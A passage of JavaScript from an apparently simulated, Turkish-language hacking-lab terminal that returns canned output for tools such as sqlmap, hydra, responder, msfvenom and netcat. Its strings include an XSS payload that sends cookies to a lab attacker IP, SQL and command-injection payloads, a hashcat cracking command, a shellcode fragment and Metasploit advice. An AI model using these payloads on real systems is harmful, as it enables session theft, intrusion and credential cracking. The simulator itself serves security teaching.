                reply = '<strong>Metasploitable 2 Java RMI (Port 1099):</strong> <code>vsftpd (21)</code> ve <code>Samba (445)</code> genelde düz Command Shell verirken, <code>1099</code> portundaki Java RMI servisi <code>use exploit/multi/misc/java_rmi_server</code> modülüyle doğrudan gelişmiş <strong>Meterpreter</strong> oturumu açar. WSL2 sanal adaptörü arkasındaysan <code>reverse_tcp</code> yerine <code>java/meterpreter/bind_tcp</code> seçmelisin.';
            } else if (q.includes('nmap')) {
                reply = '<strong>Nmap</strong>, bir sunucunun hangi kapılarının (portlarının) açık olduğunu ve arkada hangi yazılımların (nginx, ssh, mysql) çalıştığını bulan bir numaralı keşif aracıdır.';
            } else if (q.includes('bettercap') || q.includes('mitm')) {
                reply = '<strong>Bettercap</strong>, aynı ağdaki cihazların trafiğini kendi üzerinden geçirerek (ARP Spoofing) şifresiz HTTP parolalarını, cookie\'leri ve DNS isteklerini görmeni sağlayan modern MITM aracıdır.';
            } else if (q.includes('sqlmap') || q.includes('sql')) {
                reply = '<strong>SQLMap</strong>, web formları ve URL parametrelerindeki SQL Injection açıklarını otomatik test edip veritabanı isimlerini ve tabloları çıkaran araçtır.';
            } else if (q.includes('ffuf') || q.includes('gobuster')) {
                reply = '<strong>FFuf / Gobuster</strong>, bir web sitesinin görünmeyen gizli klasörlerini (<code>/admin</code>, <code>/backup.zip</code>, <code>/.env</code>) saniyede yüzlerce kelime deneyerek ortaya çıkarır.';
            } else {
                reply = `Sorun ("${esc(q)}") için öneri: Keşif için <code>nmap</code>, web için <code>ffuf</code> / <code>sqlmap</code>, MITM için <code>sudo bettercap</code> kullanabilir; çıktı aldıktan sonra <code>ai son çıktıyı açıkla</code> diyebilirsin!`;
            }

            return `<div style="border-left:3px solid #38bdf8;background:rgba(14,165,233,0.08);padding:10px 14px;border-radius:8px;margin:4px 0;font-size:12px;line-height:1.55;">
                <div style="color:#38bdf8;font-weight:800;margin-bottom:4px;">🤖 NETRUNNER AI // TAKTİK ASİSTAN</div>
                <div style="color:#e2e8f0;">${reply}</div>
            </div>`;
        }
        if (bin === 'color') {
            const arg = (tokens[1] || '').toLowerCase();
            if (!arg || !TERM_COLOR_MAP[arg]) {
                return `<span style="color:#7dd3fc;">Kullanım: color &lt;default|green|cyan|amber|purple|red|white&gt;</span>`;
            }
            const chosen = setTermColor(arg);
            return `<span style="color:${chosen.hex || '#34d399'};">[🎨] Terminal yazı rengi güncellendi (BASIC &amp; EXPERT): ${chosen.label}</span>`;
        }
        if (bin === 'hostname') {
            return lower.includes('-i') ? `<span style="color:#34d399;">192.168.1.105</span>` : `<span style="color:#e2e8f0;">SUNNY</span>`;
        }
        if (bin === 'netdiscover') {
            return `<pre style="color:#7dd3fc;font-size:11.5px;"> Currently scanning: 10.10.1.0/24   |   Screen View: Unique Hosts
 3 Captured ARP Req/Rep packets, from 3 hosts.   Total size: 180
 _____________________________________________________________________________
   IP            At MAC Address     Count     Len  MAC Vendor / Hostname
 -----------------------------------------------------------------------------
 10.10.1.1       00:50:56:c0:00:08      1      60  VMware, Inc. (Gateway)
 10.10.1.5       00:0c:29:4f:8e:12      1      60  VMware, Inc. (Metasploitable 2)
 10.10.1.12      00:0c:29:7a:11:44      1      60  VMware, Inc. (WinServer-MS17-010)</pre>`;
        }
        if (bin === 'id') return `<span style="color:#a7f3d0;">uid=1000(kali) gid=1000(kali) groups=1000(kali),27(sudo),142(wireshark)</span>`;
        if (bin === 'uname') return `<span style="color:#e2e8f0;">Linux SUNNY 6.8.11-amd64 #1 SMP PREEMPT_DYNAMIC Kali 6.8.11-1kali2 (2026-10-15) x86_64 GNU/Linux</span>`;
        if (bin === 'ip' || bin === 'route' || bin === 'arp') {
            const sub = (tokens[1] || '').toLowerCase();
            if (bin === 'route' || sub === 'r' || sub.startsWith('route')) {
                return `<pre style="color:#a7f3d0;font-size:11.5px;">default via 192.168.1.1 dev eth0 proto dhcp src 192.168.1.105 metric 100
10.10.1.0/24 via 192.168.1.1 dev eth0 proto static metric 50 (VMware Lab Subnet)
192.168.1.0/24 dev eth0 proto kernel scope link src 192.168.1.105 metric 100</pre>`;
            }
            if (bin === 'arp' || sub.startsWith('neigh')) {
                return `<pre style="color:#7dd3fc;font-size:11.5px;">192.168.1.1 dev eth0 lladdr 00:50:56:c0:00:08 REACHABLE (Router / Default Gateway)
10.10.1.5 dev eth0 lladdr 00:0c:29:4f:8e:12 STALE (Metasploitable 2 VM)
192.168.1.42 dev eth0 lladdr ${randMac()} REACHABLE (LAN Switch Peer)</pre>`;
            }
            return `<pre style="color:#a7f3d0;font-size:11.5px;">1: lo: &lt;LOOPBACK,UP,LOWER_UP&gt; mtu 65536 qdisc noqueue state UNKNOWN
    inet 127.0.0.1/8 scope host lo
2: eth0: &lt;BROADCAST,MULTICAST,UP,LOWER_UP&gt; mtu 1500 qdisc fq_codel state UP
    link/ether 08:00:27:fa:41:99 brd ff:ff:ff:ff:ff:ff
    inet 192.168.1.105/24 brd 192.168.1.255 scope global dynamic eth0</pre>`;
        }
        if (bin === 'ps') {
            return `<pre style="color:#e2e8f0;font-size:11.5px;">USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.1 168940 13200 ?        Ss   00:01   0:02 /sbin/init
root         412  0.1  0.4  72410 18400 ?        Ss   00:02   0:01 sshd: /usr/sbin/sshd -D
www-data    1184  0.8  1.9 892410 74200 ?        Sl   00:05   0:14 dotnet CyberBlog.dll --urls http://0.0.0.0:5000
kali        ${rand(2200,3900)}  0.2  0.3  14200  5400 pts/0    Ss   ${t}   0:00 /bin/bash</pre>`;
        }
        if (bin === 'python3' || bin === 'python2' || bin === 'python') {
            const scriptName = tokens.slice(1).find(x => x.endsWith('.py')) || 'exploit.py';
            const target = tokens.find(x => x.startsWith('http') || /^\d+\.\d+\.\d+\.\d+$/.test(x)) || '10.10.1.5';
            return `<pre style="color:#fbbf24;font-size:11.5px;line-height:1.45;">[${t}] [*] Executing ${esc(scriptName)} against ${esc(target)}...
[*] Loading proxy/thread pool (256 workers) -> Target: ${esc(target)}
<span style="color:#34d399;">[+] Socket flood / CFB bypass simulation active (${rand(1800, 4900)} req/s) | Safe Lab Mode</span>
[*] Press Ctrl+C to abort (${full})</pre>`;
        }
        if (bin === 'set' || lower.includes('arp.spoof') || lower.includes('dns.spoof')) {
            return `<pre style="color:#f43f5e;font-size:11.5px;line-height:1.45;">[${t}] [bettercap.eval] Applying MITM rule: ${esc(trimmed)}
[${t}] [sys.log] [inf] arp.spoof / dns.spoof module armed on eth0 (192.168.1.105)
<span style="color:#34d399;">[+] Poisoning active -> Intercepted packets routing through 192.168.1.105</span></pre>`;
        }
        if (bin === 'watch' || bin === '#' || bin.startsWith('$') || bin.startsWith('"')) {
            return `<pre style="color:#7dd3fc;font-size:11.5px;">[${t}] Shell expression evaluated: ${esc(trimmed)}
<span style="color:#34d399;">[+] Live watch/variable tick -> 10.10.1.5:443 [ESTABLISHED] | RTT: ${rand(2,14)}ms</span></pre>`;
        }

        // === AUTHENTIC REAL-WORLD CLI ENGINES FOR ALL REMAINING 95 BINARIES ===
        if (bin === 'gobuster') {
            const url = getFlag(tokens, '-u') || 'http://10.10.1.5';
            return `<pre style="color:#a7f3d0;font-size:11.5px;line-height:1.45;">===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) &amp; Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     ${esc(url)}
[+] Method:                  GET
[+] Threads:                 25
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
===============================================================
Starting gobuster in directory enumeration mode (${full})
===============================================================
/admin                (Status: 301) [Size: 178] [--&gt; ${esc(url)}/admin/]
/api                  (Status: 200) [Size: ${rand(420,980)}]
/backup               (Status: 403) [Size: 277]
/uploads              (Status: 301) [Size: 180] [--&gt; ${esc(url)}/uploads/]
/robots.txt           (Status: 200) [Size: 64]
===============================================================
Finished (${t})</pre>`;
        }

        if (bin === 'sqlmap') {
            const url = getFlag(tokens, '-u') || 'http://10.10.1.5/item.php?id=1';
            return `<pre style="color:#7dd3fc;font-size:11.5px;line-height:1.45;">        ___
       __H__
 ___ ___[)]_____ ___ ___  {1.8.4#stable}
|_ -| . [(]     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[${t}] [INFO] testing connection to the target URL '${esc(url)}'
[${t}] [INFO] checking if the target is protected by some kind of WAF/IPS
[${t}] [INFO] testing if the target URL content is stable
[${t}] [INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable (possible DBMS: 'MySQL')
[${t}] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[${t}] [INFO] GET parameter 'id' appears to be 'AND boolean-based blind' injectable
[${t}] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)'
[${t}] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'
[${t}] [CRITICAL] <span style="color:#34d399;">GET parameter 'id' is vulnerable!</span>
---
Parameter: id (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: id=-1 UNION ALL SELECT NULL,CONCAT(0x7170,version(),0x7170),NULL,NULL-- -
---
[${t}] [INFO] the back-end DBMS is MySQL &gt;= 8.0.39
available databases [3]:
[*] information_schema
[*] <span style="color:#fde047;">prod_app_db</span>
[*] users_vault
[${t}] [INFO] fetched data logged to '/home/kali/.local/share/sqlmap/output/${rand(100,999)}/'</pre>`;
        }

        if (bin === 'hydra' || bin === 'medusa' || bin === 'patator') {
            const user = getFlag(tokens, '-l') || 'admin';
            const host = tokens.find(x => /^\d+\.\d+\.\d+\.\d+$/.test(x)) || '10.10.1.5';
            return `<pre style="color:#fca5a5;font-size:11.5px;line-height:1.45;">Hydra v9.5 (c) 2023 by van Hauser/THC &amp; David Maciejak
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries
[${t}] [ATTEMPT] target ${esc(host)} - login "${esc(user)}" - pass "123456" - 1 of 14344399
[${t}] [ATTEMPT] target ${esc(host)} - login "${esc(user)}" - pass "admin123" - 184 of 14344399
<span style="color:#34d399;font-weight:800;">[22][ssh] host: ${esc(host)}   login: ${esc(user)}   password: P@ssw0rd${rand(2024,2026)}!</span>
1 of 1 target successfully completed, 1 valid password found (${full})</pre>`;
        }

        if (bin === 'whatweb') {
            const url = tokens.slice(1).find(x => !x.startsWith('-')) || 'http://10.10.1.5';
            return `<pre style="color:#a7f3d0;font-size:11.5px;">${esc(url)} [200 OK] Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.24.0], IP[10.10.1.5], JQuery[3.7.1], Script, Title[Corporate Intranet Portal]</pre>`;
        }

        if (bin === 'sublist3r' || bin === 'waybackurls' || bin === 'arjun') {
            const dom = getFlag(tokens, '-d', '-u') || tokens.slice(1).find(x => !x.startsWith('-')) || 'lfl.corp';
            if (bin === 'arjun') {
                return `<pre style="color:#7dd3fc;font-size:11.5px;">[${t}] Probing the target for stability -> ${esc(dom)}
[${t}] Analysing HTTP response for anomalies
[+] Heuristic scanner found 3 parameters: <span style="color:#34d399;">debug, admin_token, redirect_url</span></pre>`;
            }
            return `<pre style="color:#a7f3d0;font-size:11.5px;">[-] Enumerating endpoints/subdomains for ${esc(dom)} (${t})
https://api.${esc(dom)}/v1/health
https://admin-dev.${esc(dom)}/login
https://vpn.${esc(dom)}/remote
https://cdn.${esc(dom)}/backup_2025.tar.gz</pre>`;
        }

        if (bin === 'dalfox') {
            return `<pre style="color:#fbbf24;font-size:11.5px;line-height:1.45;">[${t}] [DALFOX] Target: http://10.10.1.5/search?q=FUZZ
[G] Found Reflected XSS via DOM analysis!
<span style="color:#f87171;">[V] Triggered Payload: &lt;svg/onload=fetch('http://192.168.1.105:8080/?c='+document.cookie)&gt;</span>
<span style="color:#34d399;">[+] Cookie Exfil Ready | Severity: HIGH (CVSS 8.2)</span></pre>`;
        }
        if (bin === 'commix') {
            return `<pre style="color:#f87171;font-size:11.5px;line-height:1.45;">[${t}] [COMMIX] Testing OS Command Injection on parameter 'ip'...
[+] Heuristic test shows parameter 'ip' is injectable via ';' (Time-based &amp; Classic)
<span style="color:#34d399;">[+] Payload: 127.0.0.1; id; uname -a</span>
commix(os_shell) &gt; uid=33(www-data) gid=33(www-data) groups=33(www-data)</pre>`;
        }
        if (bin === 'wpscan' || bin === 'nuclei') {
            return `<pre style="color:#fbbf24;font-size:11.5px;">[${t}] [${bin.toUpperCase()}] Scanning target 10.10.1.5 (${full})
<span style="color:#f87171;">[CRITICAL] [CVE-2024-${rand(2100,4999)}] Template matched on /wp-content/plugins/file-manager/</span>
<span style="color:#34d399;">[POC] Unauthenticated RCE verified safely in sandbox | CVSS 9.8</span>
[${t}] Scan completed in ${rand(2,7)}.${rand(10,99)}s</pre>`;
        }

        if (bin === 'nping' || bin === 'fping' || bin === 'tcpping' || bin === 'scapy') {
            const target = tokens.slice(1).find(x => !x.startsWith('-')) || '10.10.1.5';
            return `<pre style="color:#7dd3fc;font-size:11.5px;">[${t}] ${bin} probe -> ${esc(target)}
SENT (0.0142s) TCP 192.168.1.105:${rand(40000,59000)} &gt; ${esc(target)}:80 S ttl=64 id=${rand(1000,9000)}
RCVD (0.0${rand(18,49)}s) TCP ${esc(target)}:80 &gt; 192.168.1.105 SA ttl=64
${esc(target)} is alive (RTT: ${rand(1,4)}.${rand(10,89)} ms)</pre>`;
        }

        if (bin === 'responder') {
            const vicIp = '192.168.1.' + rand(15, 85);
            return `<pre style="color:#fbbf24;font-size:11.5px;line-height:1.45;">                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|   v3.1.4.0
                   |__|
[+] Listening for events on eth0 (192.168.1.105)...
[LLMNR]  Poisoned answer sent to ${vicIp} for name fileserver01
[SMB]    NTLMv2-SSP Client   : ${vicIp}
[SMB]    NTLMv2-SSP Username : LFL\\svc_backup
<span style="color:#34d399;">[SMB]    NTLMv2-SSP Hash     : svc_backup::LFL:1122334455667788:9F8E7D6C5B4A3210A1B2C3D4E5F60718:0101000000000000</span>
<span style="color:#94a3b8;">[*] Kırmak için: hashcat -m 5600 ntlmv2.txt rockyou.txt</span></pre>`;
        }

        if (bin === 'arpspoof' || bin === 'ettercap' || bin === 'driftnet') {
            const vicIp = '192.168.1.' + rand(20, 75);
            const vicMac = randMac();
            return `<pre style="color:#fbbf24;font-size:11.5px;line-height:1.45;">[${t}] [${bin.toUpperCase()} MITM] Target: ${vicIp} (${vicMac}) &lt;--&gt; Gateway: 192.168.1.1
08:00:27:fa:41:99 ${vicMac} 0806 42: arp reply 192.168.1.1 is-at 08:00:27:fa:41:99
08:00:27:fa:41:99 ${vicMac} 0806 42: arp reply ${vicIp} is-at 08:00:27:fa:41:99
<span style="color:#34d399;">[SNIFFED HTTP] ${vicIp} -&gt; 10.10.1.5:80 | Authorization: Basic YWRtaW46TEZMMjAyNiE= (admin:LFL2026!)</span>
<span style="color:#7dd3fc;">[*] Çift yönlü MITM köprüsü aktif — paketler 192.168.1.105 üzerinden akıyor.</span></pre>`;
        }

        if (bin === 'macchanger') {
            return `<pre style="color:#a7f3d0;font-size:11.5px;">Current MAC:   08:00:27:fa:41:99 (Oracle VirtualBox)
Permanent MAC: 08:00:27:fa:41:99 (Oracle VirtualBox)
New MAC:       <span style="color:#34d399;">${randMac()} (unknown)</span></pre>`;
        }

        if (bin === 'hashid' || bin === 'cewl' || bin === 'crunch' || bin === 'fcrackzip' || bin === 'pdfcrack') {
            if (bin === 'hashid') {
                return `<pre style="color:#7dd3fc;font-size:11.5px;">Analyzing hash input (${t})...
[+] Blowfish(OpenBSD) / bcrypt
[+] Woltlab Burning Board 4.x
[+] SHA-256 / NTLM (Candidate)</pre>`;
            }
            return `<pre style="color:#34d399;font-size:11.5px;">[${t}] [${bin}] Generated/Cracked ${rand(420, 4800)} entries -> <span style="color:#fde047;">PASS FOUND: S3cr3tV@ult!</span> (${rand(1,3)}.${rand(10,89)}s)</pre>`;
        }

        if (bin === 'msfvenom') {
            if (lower.includes('-l payloads') || lower.includes('--list payloads')) {
                return `<pre style="color:#7dd3fc;font-size:11.5px;">Framework Payloads (msfvenom lab):
  windows/x64/meterpreter/reverse_tcp    Windows x64 Meterpreter Reverse TCP
  linux/x64/meterpreter/reverse_tcp      Linux x64 Meterpreter Reverse TCP
  java/meterpreter/reverse_tcp           Java Meterpreter Reverse TCP
  java/meterpreter/bind_tcp              Java Meterpreter Bind TCP (WSL2 Uyumlu)
  php/meterpreter_reverse_tcp            PHP Meterpreter Reverse TCP
  cmd/unix/reverse_bash                  Unix Command Shell Reverse Bash</pre>`;
            }
            if (lower.includes('-l encoders') || lower.includes('--list encoders')) {
                return `<pre style="color:#a7f3d0;font-size:11.5px;">Framework Encoders:
  x86/shikata_ga_nai    excellent  Polymorphic XOR Additive Feedback Encoder
  x64/xor_dynamic       normal     Dynamic key XOR Encoder
  cmd/powershell_base64 excellent  Powershell Base64 Command Encoder</pre>`;
            }
            const payload = getFlag(tokens, '-p') || 'linux/x64/meterpreter/reverse_tcp';
            const fmt = getFlag(tokens, '-f') || (payload.includes('windows') ? 'exe' : (payload.includes('java') ? 'jar' : 'elf'));
            const enc = getFlag(tokens, '-e') || 'x64/xor_dynamic';
            const lhost = (trimmed.match(/LHOST=([^\s]+)/i) || [])[1] || '192.168.1.105';
            const lport = (trimmed.match(/LPORT=([^\s]+)/i) || [])[1] || '4444';
            return `<pre style="color:#f87171;font-size:11.5px;line-height:1.45;">[-] No platform was selected, choosing Msf::Module::Platform from payload
[-] Selected Payload : ${esc(payload)}
[-] LHOST / LPORT    : ${esc(lhost)}:${esc(lport)}
[*] Attempting to encode payload with 1 iterations of ${esc(enc)}
[+] ${esc(enc)} succeeded with size 218 bytes (iteration=0)
<span style="color:#fde047;">unsigned char buf[] =
"\\xfc\\x48\\x83\\xe4\\xf0\\xe8\\xc0\\x00\\x00\\x00\\x41\\x51\\x41\\x50\\x52"
"\\x51\\x56\\x48\\x31\\xd2\\x65\\x48\\x8b\\x52\\x60\\x48\\x8b\\x52\\x18\\x48";</span>
Payload size: 218 bytes | Format: ${esc(fmt)} | Final artifact: ${rand(310, 7400)} bytes
<span style="color:#34d399;">[+] Payload üretildi: /home/kali/payload.${esc(fmt)} (SHA256: a94f${rand(1000,9999)}...e12c) — Dinlemek için: msfconsole / nc -lvnp ${esc(lport)}</span></pre>`;
        }

        if ((bin === 'nc' || bin === 'ncat') && (lower.includes('-l') || lower.includes('4444'))) {
            const lport = tokens.find(x => /^\d{2,5}$/.test(x)) || '4444';
            return `<pre style="color:#34d399;font-size:11.5px;line-height:1.45;">listening on [any] ${esc(lport)} ...
[${t}] connect to [192.168.1.105] from (UNKNOWN) [10.10.1.5] ${rand(49152,61000)}
<span style="color:#fde047;">Linux target-prod 5.15.0-91-generic x86_64 GNU/Linux</span>
target@prod:/var/www/html$ id
<span style="color:#7dd3fc;">uid=33(www-data) gid=33(www-data) groups=33(www-data)</span></pre>`;
        }

        if (bin === 'nc' || bin === 'ncat' || bin === 'socat' || bin === 'chisel' || bin === 'proxychains' || bin === 'ligolo-ng' || bin === 'ssh' || bin === 'ssh-copy-id') {
            return `<pre style="color:#a7f3d0;font-size:11.5px;">[${t}] [${bin}] Tunnel / Socket initialized on 0.0.0.0:${rand(4444,9050)}
[proxychains/tunnel] Strict chain ... 127.0.0.1:9050 &lt;--&gt; 10.10.1.5:443 ... <span style="color:#34d399;">OK (RTT ${rand(8,29)}ms)</span></pre>`;
        }

        if (bin === 'chkrootkit' || bin === 'rkhunter' || bin === 'aureport' || bin === 'sysctl') {
            return `<pre style="color:#34d399;font-size:11.5px;">[${t}] System Integrity Audit (${bin})
Checking 'sshd'...                                         not infected
Checking 'netstat'...                                      not infected
net.ipv4.tcp_syncookies = 1
net.ipv4.conf.all.rp_filter = 1
Audit Summary: 0 rootkits, ${rand(2,8)} hardened kernel parameters verified (${full})</pre>`;
        }

        if (bin === 'slowhttptest' || bin === 'wrk') {
            return `<pre style="color:#fbbf24;font-size:11.5px;">Running 10s HTTP benchmark/stress test @ http://10.10.1.5/ (${full})
  4 threads and 100 connections
  Latency   ${rand(4,18)}.${rand(10,99)}ms   Requests/sec: ${rand(4200, 11800)}
  Socket errors: connect 0, read 0, write 0, timeout 0</pre>`;
        }

        if (bin.includes('get-nettcpconnection') || bin.includes('test-netconnection') || bin.includes('get-filehash') || bin.includes('get-eventlog') || bin.includes('check-certificate')) {
            return `<pre style="color:#7dd3fc;font-size:11.5px;">PS C:\Users\burak_wyxz&gt; ${esc(trimmed)}

LocalAddress    LocalPort RemoteAddress   RemotePort State       OwningProcess
------------    --------- -------------   ---------- -----       -------------
192.168.1.105   ${rand(49152,61000)}     10.10.1.5       443        Established ${rand(1400,5800)}
0.0.0.0         445       0.0.0.0         0          Listen      4
Algorithm: SHA256 | Hash: E3B0C44298FC1C149AFBF4C8996FB92427AE41E4649B934CA495991B7852B855 (${full})</pre>`;
        }

        if (bin === 'chmod' || bin === 'chown') {
            return `<span style="color:#34d399;">[+] Permissions/Ownership updated cleanly (${t}).</span>`;
        }
        if (bin === 'df') {
            return `<pre style="color:#e2e8f0;font-size:11.5px;">Filesystem      Size  Used Avail Use% Mounted on
/dev/sda1       120G   38G   76G  34% /
tmpfs           7.8G   12M  7.8G   1% /dev/shm</pre>`;
        }
        if (bin === 'free') {
            return `<pre style="color:#e2e8f0;font-size:11.5px;">               total        used        free      shared  buff/cache   available
Mem:            15Gi       4.2Gi       8.1Gi       240Mi       3.3Gi        11Gi
Swap:          2.0Gi          0B       2.0Gi</pre>`;
        }
        if (bin === 'ghidra' || bin === 'cve-search' || bin === 'routersploit') {
            return `<pre style="color:#c084fc;font-size:11.5px;">[${t}] [${bin}] Project/Database initialized -> Loaded symbols &amp; CVE index (${rand(140,420)}ms)
[+] Decompiled entry_main() @ 0x004011a0 | Found 2 security advisories.</pre>`;
        }

        if (bin === 'ffuf') {
            const url = getFlag(tokens, '-u') || 'http://10.10.1.5/FUZZ';
            const wl = getFlag(tokens, '-w') || '/usr/share/wordlists/dirb/common.txt';
            const threads = getFlag(tokens, '-t') || '40';
            const mc = getFlag(tokens, '-mc');
            const rows = [
                { path: 'admin', status: 301, size: rand(160, 195), words: 6, lines: 8, color: '#38bdf8' },
                { path: 'api/v1', status: 200, size: rand(410, 890), words: 42, lines: 14, color: '#34d399' },
                { path: '.env', status: 403, size: 277, words: 20, lines: 10, color: '#fbbf24' },
                { path: 'backup.zip', status: 200, size: rand(24000, 98000), words: 184, lines: 92, color: '#34d399' },
                { path: 'login', status: 200, size: 1420, words: 95, lines: 38, color: '#34d399' }
            ].filter(r => !mc || mc.split(',').includes(String(r.status)));

            const rowsStr = rows.map(r =>
                `<span style="color:${r.color};">${r.path.padEnd(22, ' ')}</span> [Status: ${r.status}, Size: ${r.size}, Words: ${r.words}, Lines: ${r.lines}, Duration: ${rand(7, 36)}ms]`
            ).join('\n');

            return `<pre style="color:#e2e8f0;font-size:11.5px;line-height:1.45;">
<span style="color:#f43f5e;font-weight:800;">        /'___\\  /'___\\           /'___\\
       /\\ \\__/ /\\ \\__/  __  __  /\\ \\__/
       \\ \\ ,__\\\\ \\ ,__\\/\\ \\/\\ \\ \\ \\ ,__\\
        \\ \\ \\_/ \\ \\ \\_/\\ \\ \\_\\ \\ \\ \\ \\_/
         \\ \\_\\   \\ \\_\\  \\ \\____/  \\ \\_\\
          \\/_/    \\/_/   \\/___/    \\/_/  v2.1.0-dev</span>
________________________________________________
 :: Method           : GET
 :: URL              : ${esc(url)}
 :: Wordlist         : ${esc(wl)}
 :: Threads          : ${esc(threads)}${mc ? '\n :: Matcher          : Status ' + esc(mc) : ''}
 :: Started          : ${full}
________________________________________________
${rowsStr || '(Belirtilen -mc filtresiyle eşleşen yol bulunamadı)'}
:: Progress: [4614/4614] :: Job [1/1] :: ${rand(1180, 1850)} req/sec :: Duration: [0:00:0${rand(2,5)}] :: Errors: 0 ::</pre>`;
        }

        if (bin === 'nikto') {
            const host = getFlag(tokens, '-h', '-host') || '10.10.1.5';
            return `<pre style="color:#7dd3fc;font-size:11.5px;">- Nikto v2.5.0
---------------------------------------------------------------------------
+ Target IP:          ${esc(host)}
+ Target Port:        80
+ Start Time:         ${full} (GMT+3)
---------------------------------------------------------------------------
+ Server: nginx/1.24.0 (Ubuntu)
+ /: The anti-clickjacking X-Frame-Options header is not present.
+ <span style="color:#fbbf24;">/admin/config.php</span>: Admin configuration panel exposed!
+ <span style="color:#f87171;">/robots.txt</span>: Contains 3 disallowed entries (/backup, /internal-api, /debug).
+ 8073 requests: 0 error(s) and 3 item(s) reported (${rand(5,12)}s)</pre>`;
        }

        if (bin === 'feroxbuster' || bin === 'dirb' || bin === 'wfuzz') {
            const url = getFlag(tokens, '-u') || tokens.find(x => x.startsWith('http')) || 'http://10.10.1.5/';
            return `<pre style="color:#a7f3d0;font-size:11.5px;">[${t}] [${bin.toUpperCase()}] Target: ${esc(url)} | Threads: 50
<span style="color:#34d399;">200</span>      GET       42l      128w     2140c ${esc(url.replace(/\/$/, ''))}/index.html
<span style="color:#38bdf8;">301</span>      GET        9l       28w      312c ${esc(url.replace(/\/$/, ''))}/assets
<span style="color:#fbbf24;">403</span>      GET       10l       32w      277c ${esc(url.replace(/\/$/, ''))}/.git/HEAD
<span style="color:#34d399;">200</span>      GET       18l       64w      984c ${esc(url.replace(/\/$/, ''))}/api/health
[${t}] Finished scan in ${rand(2,6)}.${rand(10,99)}s (${rand(800,1600)} req/s)</pre>`;
        }

        if (bin === 'masscan' || bin === 'rustscan') {
            const target = tokens.slice(1).find(x => !x.startsWith('-')) || '10.10.1.5';
            const ports = (getFlag(tokens, '-p') || '22,80,443,8080').split(',');
            const pLines = ports.map(p => `Discovered open port <span style="color:#34d399;">${esc(p)}/tcp</span> on ${esc(target)}`).join('\n');
            return `<pre style="color:#7dd3fc;font-size:11.5px;">[${t}] Starting ${bin} 1.3.2 at ${full}
Initiating SYN Stealth Scan (Rate: 10000 pkt/s)
${pLines}
Completed scan in ${rand(1,3)}.${rand(11,94)} seconds.</pre>`;
        }

        if (bin === 'hping3') {
            const target = tokens.slice(1).find(x => !x.startsWith('-') && !/^\d+$/.test(x)) || '10.10.1.5';
            const port = getFlag(tokens, '-p') || '80';
            const pps = rand(8200, 14500);
            return `<pre style="color:#fca5a5;font-size:11.5px;">HPING ${esc(target)} (eth0 ${esc(target)}): S set, 40 headers + 0 data bytes
[${t}] len=46 ip=${esc(target)} ttl=64 DF id=${rand(10000,60000)} sport=${esc(port)} flags=SA seq=0 win=64240 rtt=${rand(1,4)}.${rand(1,9)} ms
[${t}] len=46 ip=${esc(target)} ttl=64 DF id=${rand(10000,60000)} sport=${esc(port)} flags=SA seq=1 win=64240 rtt=${rand(1,4)}.${rand(1,9)} ms
--- ${esc(target)} hping statistic ---
${pps} packets transmitted, ${Math.floor(pps * 0.98)} packets received, 2% packet loss </pre>`;
        }

        if (bin === 'tshark' || bin === 'tcpdump') {
            return `<pre style="color:#7dd3fc;font-size:11.5px;">Capturing on 'eth0' (${full})...
    1 ${t}.${rand(100,999)} 192.168.1.105 → 10.10.1.5    TCP 74 ${rand(40000,59999)} → 80 [SYN] Seq=0 Win=64240
    2 ${t}.${rand(100,999)} 10.10.1.5     → 192.168.1.105 TCP 74 80 → ${rand(40000,59999)} [SYN, ACK] Seq=0 Ack=1
    3 ${t}.${rand(100,999)} 192.168.1.105 → 10.10.1.5    HTTP 182 GET /api/v1/status HTTP/1.1
    4 ${t}.${rand(100,999)} 192.168.1.105 → 8.8.8.8      DNS 76 Standard query A target-corp.com
${rand(4,12)} packets captured on eth0</pre>`;
        }

        if (bin === 'john' || bin === 'hashcat') {
            return `<pre style="color:#fbbf24;font-size:11.5px;">[${t}] ${bin} session started (Wordlist: rockyou.txt | GPU/AVX2)
Loaded 3 password hashes with 3 different salts (bcrypt / NTLM)
<span style="color:#34d399;">admin:$2y$10$9xK... -> Summer2026!</span>   (${rand(1200, 4800)} H/s)
<span style="color:#34d399;">db_svc:8846f7eaee8fb117ad06bdd830b7586c -> P@ssw0rd123</span>
Session.Name: lfl_crack_${rand(10,99)} | Status: Cracked 2/3 (66.7%) in ${rand(1,4)}.${rand(10,89)}s</pre>`;
        }

        if (bin === 'aircrack-ng' || bin === 'airodump-ng' || bin === 'aireplay-ng' || bin === 'airmon-ng') {
            return `<pre style="color:#c084fc;font-size:11.5px;">[${t}] CH  6 ][ Elapsed: ${rand(4,18)} s ][ ${full}
 BSSID              PWR  Beacons    #Data  CH  MB   ENC   CIPHER  ESSID
 ${randMac()}  -${rand(38,54)}       ${rand(20,90)}       ${rand(5,45)}   6  54e  WPA2  CCMP    CorpNet_5GHz
 ${randMac()}  -${rand(60,78)}       ${rand(10,40)}        0  11  54e  WPA3  SAE     Guest_Net
<span style="color:#34d399;">[ WPA Handshake Captured: ${randMac()} | KEY FOUND! [ Tr0ub4dor&3 ] ]</span></pre>`;
        }

        if (bin === 'searchsploit') {
            const q = tokens.slice(1).join(' ') || 'nginx';
            return `<pre style="color:#a7f3d0;font-size:11.5px;">------------------------------------------------------------ ---------------------------------
 Exploit Title (${esc(q)}) - ${full}         |  Path
------------------------------------------------------------ ---------------------------------
${esc(q)} - Remote Auth Bypass (PoC)                           | linux/remote/${rand(48000,51999)}.py
Linux Kernel 5.x - DirtyPipe Local Privilege Escalation      | linux/local/50808.c
Apache/PHP CGI - Argument Injection RCE                      | multiple/webapps/51204.py
------------------------------------------------------------ ---------------------------------</pre>`;
        }

